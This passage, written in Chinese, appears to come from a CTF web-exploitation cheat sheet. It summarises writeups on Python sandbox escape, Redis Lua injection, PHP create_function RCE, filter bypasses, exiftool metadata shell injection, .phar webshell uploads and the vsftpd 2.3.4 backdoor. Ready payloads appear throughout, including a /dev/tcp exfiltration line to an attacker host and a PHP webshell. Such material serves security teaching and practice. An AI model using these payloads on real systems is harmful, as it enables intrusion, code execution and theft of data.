**关键洞察：** 用空白对象替换 `__builtins__` 可拦截 `__import__`、`open` 和 `eval`，但类树遍历仍能到达沙箱建立前导入的任何模块。任何 Python eval 如果不同时把 `__builtins__` 替换为 `{"__builtins__": {}}` *并*限制 globals，就都可以通过 `().__class__.__base__.__subclasses__()` 绕过。留意框架级 eval，如 Django 模板（`{% eval %}`）、web.py `reparam`、带自定义过滤器的 Flask Jinja 以及 Mako `<%...%>` 块。

**参考：** HITCON CTF 2018——Oh My Raddit v2，writeup 11931

---

## 通过 redis.call() 进行 Redis Lua 注入（HumanCTF 2018）

**模式：** 应用运行 Redis Lua 脚本时，将用户控制的参数拼接到脚本源码中，而非作为 `ARGV` 传入。攻击者跳出字符串字面量并调用 `redis.call('GET', 'admin')`——Lua 直接访问 Redis 的桥梁——以读取被拦截的键。

```lua
-- Vulnerable script (string-concatenated)
local script = "return redis.call('GET', '" .. user_key .. "')"
redis.eval(script, 0)
```

```text
# Injected parameter
?n=123') and redis.call('get', 'admin') --

# Final Lua:
return redis.call('GET', '123') and redis.call('get', 'admin') -- ')
```

```python
import requests
r = requests.get("http://target/admin", params={
    "n": "123') and redis.call('get', 'admin') --"
})
print(r.text)
```

**关键洞察：** Redis Lua 脚本暴露 `redis.call()` 和 `redis.pcall()`——它们是 Lua 中预期的 Redis 桥梁，因此一旦发生任何 Lua 注入，HTTP 层的 Redis 命令黑名单就毫无用处。始终通过 `KEYS[...]` / `ARGV[...]` 传递不可信值，绝不要将它们拼接到脚本正文中。当 Lua 不可避免时，使用 `redis-cli SCRIPT LOAD` + 签名的 SHA1 对脚本进行沙箱化，并拒绝客户端未预编译的脚本。

**参考：** HumanCTF / HackOver 2018——No vuln, trust me，writeup 11816

---

## PHP create_function 字符串插值 RCE（FireShell 2019）

**模式：** 经典 PHP gadget：服务器调用 `create_function('$a, $b', 'return strcmp($a->'.$order.', $b->'.$order.');')`，其中 `$order` 受用户控制。提供 `; system($_GET[c]); return 0; //` 以提前闭合 `strcmp`，并在生成的匿名函数内部运行任意 PHP。

```text
order=;system($_GET[c]);return 0;//
&c=id
```

**关键洞察：** 任何从字符串构建代码并交给 `eval`/`create_function`/`assert` 的 PHP 函数，只要分号/注释技巧得当，就能接受任意 PHP。在遗留代码库中 grep `create_function`——它在 PHP 8 中已移除，但在模仿 2018 年代应用的 CTF 中仍很常见。

**参考：** FireShell CTF 2019——Bad injections，writeup 12917

---

## php://input + NULL 字节 + ~ 按位 base64 过滤器绕过（DefCamp 2018）

**模式：** `include` 端点期望一个 base64 编码的文件名。`base64_decode` 对无效输入静默失败，但文件名仍会被写出为 `$name.php`。注入 `name=z.php%00` 对写出的文件名做 NULL 截断，然后通过 POST 发送 `data=_`.`~\x9c\x9e\x8b` → `php://input`。PHP 的按位取反运算符（`~`）将非 base64 字节变为类似 `cat` 的 ASCII 操作码，从而规避 base64 校验器，同时仍将可执行 PHP 写入磁盘。

```text
GET: ?name=z.php%00&file=php://input
POST body: <?=`~(chr(0x9c).chr(0x9e).chr(0x8b))`?>
```

随后请求 `GET /z.php?c=cat%20/flag`。

**关键洞察：** 仅检查 URL 编码名称的写入侧过滤器可被 `%00` 绕过。仅检查 base64 字母表的读取侧过滤器可被 PHP 的非字符串按位运算符绕过——它们生成相同的操作码，却从不匹配过滤正则。

**参考：** DefCamp CTF Finals 2018——Scribbles，writeup 12131

---

## 通过 exiftool 的 EXIF ImageDescription 进行 Shell 注入（OTW Advent 2018）

**模式：** 服务器对上传的图片运行 `exiftool`，并将 `-ImageDescription` 字段未经引号地粘贴到 shell 命令中。通过攻击者设置的 exiftool 写入，将 `; command`（或 `$(cmd)`）直接注入元数据，然后上传。

```bash
exiftool -ImageDescription="Santa ; /bin/bash -c 'cat /opt/flag > /dev/tcp/attacker/8081'" evil.jpg
curl -F upload=@evil.jpg http://target/
```

**关键洞察：** 使用 `exiftool`、`identify` 或 `ffprobe` 解析元数据的图片上传汇聚点，常将结果直接管道给 `exec`/`system`/`sh -c`。任何元数据字符串字段——`ImageDescription`、`Artist`、`Software`、GPS 标签——都是 shell 注入向量。修复方法：使用 `escapeshellarg()`，或将元数据导出为 JSON 并白名单字段名。

**参考：** OverTheWire Advent 2018——Santa's little recorders，writeup 12753

---

## 针对 PHP 上传黑名单的 .phar 扩展名绕过（35C3 2018）

**模式：** Apache 的 PHP 处理器默认也匹配 `.phar`，但上传过滤器通常只将 `.php`、`.phtml`、`.phps` 列入黑名单。将你的 shell 重命名为 `.phar`，向合法图片追加 PHP payload，上传——Apache 处理器会将其解析为 PHP。可穿透许多 XSS 防护 / 图片上传流程。

```http
POST /upload HTTP/1.1
filename=shell.phar

[JPEG header] <?php system($_GET["c"]); ?>
```

**关键洞察：** 始终枚举 PHP 处理器接受的所有扩展名。在默认配置中包括 `.php`、`.phtml`、`.phps`、`.php3`、`.php4`、`.php5`、`.php7` 和 `.phar`。上传黑名单需要包含所有这些。

**参考：** 35C3 CTF 2018——express-yourself，writeup 12880

---

## vsftpd 2.3.4 笑脸后门（P.W.N. CTF 2018）

**模式：** vsftpd 2.3.4 发布时带有被篡改的源码（CVE-2011-2523）：任何以 `:)` 结尾的用户名都会在 TCP 端口 6200 上触发 bind shell。通过 FTP banner 或服务指纹检测易受攻击的版本；触发后门；连接 6200 端口获取 root shell。

```bash
ftp target 21
USER anonymous:)
nc target 6200
```

**关键洞察：** 供应链后门永存。任何运行 vsftpd 2.3.4（banner 中的版本字符串）的 FTP 服务器都有此问题。同一类后门还影响过 proftpd-1.3.3c 和 unreal-ircd-3.2.8.1——请记住这一组。

**参考：** P.W.N. CTF 2018——Very Secure FTP，writeup 12060

---

*另见：[server-side.md](server-side.md)，涵盖核心注入攻击（SQLi、SSTI、SSRF、XXE、命令注入、PHP 类型杂耍、PHP 文件包含）。*
